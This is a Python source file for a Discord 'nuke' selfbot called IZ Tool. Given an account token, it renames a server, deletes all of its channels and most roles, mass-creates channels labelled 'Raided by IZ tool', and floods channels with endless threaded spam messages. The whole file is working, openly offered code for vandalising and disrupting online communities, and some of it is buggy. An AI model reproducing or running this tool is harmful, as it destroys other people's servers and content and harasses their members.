import os
import requests
import threading
import time
from rgbprint import gradient_print

menu = r"""
                ____        _     __
               / __ \____ _(_)___/ /
              / /_/ / __ `/ / __  / 
             / _, _/ /_/ / / /_/ /  
            /_/ |_|\__,_/_/\__,_/   
                        
            >> (SelfBot Verison) <<
"""
menu2 = """
[0] Back to main
[1] Nuke
[2] Message Spam
[3] Delete Channel
[4] Create Channel
[5] Create Role
[6] Delete Role
"""

def show_menu():
    gradient_print(menu, menu2, start_color=(0,0,0), end_color=(255,255,255))

def is_user_token_valid(token):
    headers = {"Authorization": f"Bearer {token}"}
    response = requests.get("https://discord.com/api/v9/users/@me", headers=headers)
    return response.status_code == 200

def create_webhook(channel_id, headers):
    webhook_data = {"name": "spam-webhook"}
    response = requests.post(f"https://discord.com/api/v9/channels/{channel_id}/webhooks", headers=headers, json=webhook_data)
    if response.status_code == 201:
        webhook = response.json()
        return f"https://discord.com/api/webhooks/{webhook['id']}/{webhook['token']}"
    return None

def spam_channel(channel_id, headers, spam_message):
    while True:
        requests.post(f"https://discord.com/api/v9/channels/{channel_id}/messages", headers=headers, json={"content": spam_message})
        time.sleep(0.5)

def nuke(token):
    guild_id = input(
    gradient_print("Guild ID >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
    )
    channel_count = int(input(
    gradient_print("Number of Channels to Create >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
    ))
    spam_message = input(
    gradient_print("Message to Spam >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
    )
    new_name = input(
    gradient_print("New Server Name >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
    )
    new_icon_url = input(
    gradient_print("New Server Icon URL >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
    )
    gradient_print("[?] Operation in progress [?]",
               start_color=(139,0,0), end_color=(255,99,71))

    headers = {"Authorization": f"Bearer {token}"}

    requests.patch(f"https://discord.com/api/v9/guilds/{guild_id}", headers=headers, json={"name": new_name, "icon": new_icon_url})

    channels = requests.get(f"https://discord.com/api/v9/guilds/{guild_id}/channels", headers=headers).json()
    for channel in channels:
        requests.delete(f"https://discord.com/api/v9/channels/{channel['id']}", headers=headers)
        time.sleep(0.1)

    created_channels = []
    for i in range(channel_count):
        channel_data = {"name": "Raided by IZ tool ", "type": 0}
        new_channel = requests.post(f"https://discord.com/api/v9/guilds/{guild_id}/channels", headers=headers, json=channel_data).json()
        created_channels.append(new_channel['id'])
        time.sleep(0.1)

    webhooks = []
    for channel_id in created_channels:
        webhook_url = create_webhook(channel_id, headers)
        if webhook_url:
            webhooks.append(webhook_url)
            time.sleep(1)

    for webhook_url in webhooks:
        threading.Thread(target=create_webhook, args=(webhook_url, spam_message)).start()

    for channel_id in created_channels:
        threading.Thread(target=spam_channel, args=(channel_id, headers, spam_message)).start()

def message_spam(token):
    guild_id = input(
    gradient_print("Guild ID >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)
    spam_message = input(
    gradient_print("Message to Spam >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)

    gradient_print("[?] Spam en cours [?]",
               start_color=(139,0,0), end_color=(255,99,71))


    headers = {"Authorization": f"Bearer {token}"}
    channels = requests.get(f"https://discord.com/api/v9/guilds/{guild_id}/channels", headers=headers).json()

    for channel in channels:
        threading.Thread(target=spam_channel, args=(channel['id'], headers, spam_message)).start()

def delete_channel(token):
    guild_id = input(
    gradient_print("Guild ID >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)
    gradient_print("[?] Delete Channel en cours [?]",
               start_color=(139,0,0), end_color=(255,99,71))
    headers = {"Authorization": f"Bearer {token}"}
    channels = requests.get(f"https://discord.com/api/v9/guilds/{guild_id}/channels", headers=headers).json()
    for channel in channels:
        requests.delete(f"https://discord.com/api/v9/channels/{channel['id']}", headers=headers)
        time.sleep(0.1)

def create_channel(token):
    guild_id = input(
    gradient_print("Guild ID >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)
    channel_name = input(
    gradient_print("Channel Name >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)
    channel_count = int(input(
    gradient_print("Number of Channels to Create >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
))
    gradient_print("[?] Mass Channel en cours [?]",
               start_color=(139,0,0), end_color=(255,99,71))

    headers = {"Authorization": f"Bearer {token}"}
    for _ in range(channel_count):
        channel_data = {"name": channel_name, "type": 0}
        requests.post(f"https://discord.com/api/v9/guilds/{guild_id}/channels", headers=headers, json=channel_data)
        time.sleep(0.1)

def create_role(token):
    guild_id = input(
    gradient_print("Guild ID >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)
    role_name = input(
    gradient_print("Role Name >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)

    role_count = int(input(
        gradient_print("Number of Roles to Create >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
))

    gradient_print("[?] Mass Role en cours [?]",
               start_color=(139,0,0), end_color=(255,99,71))


    headers = {"Authorization": f"Bearer {token}"}
    for _ in range(role_count):
        role_data = {"name": role_name}
        requests.post(f"https://discord.com/api/v9/guilds/{guild_id}/roles", headers=headers, json=role_data)
        time.sleep(0.1)

def delete_role(token):
    guild_id = input(
    gradient_print("Guild ID >> ",
                   start_color=(128,128,128), end_color=(255,255,255),
                   return_str=True)
)

    gradient_print("[?] Delete Role en cours [?]",
               start_color=(139,0,0), end_color=(255,99,71))


    headers = {"Authorization": f"Bearer {token}"}
    roles = requests.get(f"https://discord.com/api/v9/guilds/{guild_id}/roles", headers=headers).json()

    for role in roles:
        if role['name'] != "@everyone":
            requests.delete(f"https://discord.com/api/v9/guilds/{guild_id}/roles/{role['id']}", headers=headers)
            time.sleep(0.1)

def main():
    while True:
        os.system('cls' if os.name == 'nt' else 'clear')
        show_menu()
        try:
            gradient_print("┌───( User@IZTool )─/Main ]", start_color=(128, 128, 128), end_color=(255, 255, 255),)
            choice = int(input("└─ $"))
            if choice == 0:
                os.system('python IZ_Tool.py')
                break
            elif choice == 1:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(0,0,0), end_color=(255,255,255))
                token = input('\033[31mToken >> \033[0m')
                if is_user_token_valid(token):
                    nuke(token)
            elif choice == 2:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(0,0,0), end_color=(255,255,255))
                token = input('\033[31mToken >> \033[0m')
                if is_user_token_valid(token):
                    message_spam(token)
            elif choice == 3:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(0,0,0), end_color=(255,255,255))
                token = input('\033[31mToken >> \033[0m')
                if is_user_token_valid(token):
                    delete_channel(token)
            elif choice == 4:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(0,0,0), end_color=(255,255,255))
                token = input('\033[31mToken >> \033[0m')
                if is_user_token_valid(token):
                    create_channel(token)
            elif choice == 5:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(0,0,0), end_color=(255,255,255))
                token = input('\033[31mToken >> \033[0m')
                if is_user_token_valid(token):
                    create_role(token)
            elif choice == 6:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(0,0,0), end_color=(255,255,255))
                token = input('\033[31mToken >> \033[0m')
                if is_user_token_valid(token):
                    delete_role(token)
            else:
                print("\033[31m[!] Invalid choice\033[0m")
                time.sleep(1)
        except ValueError:
            print("\033[31m[!] Please enter a number\033[0m")
            time.sleep(1)

if __name__ == "__main__":
    main()
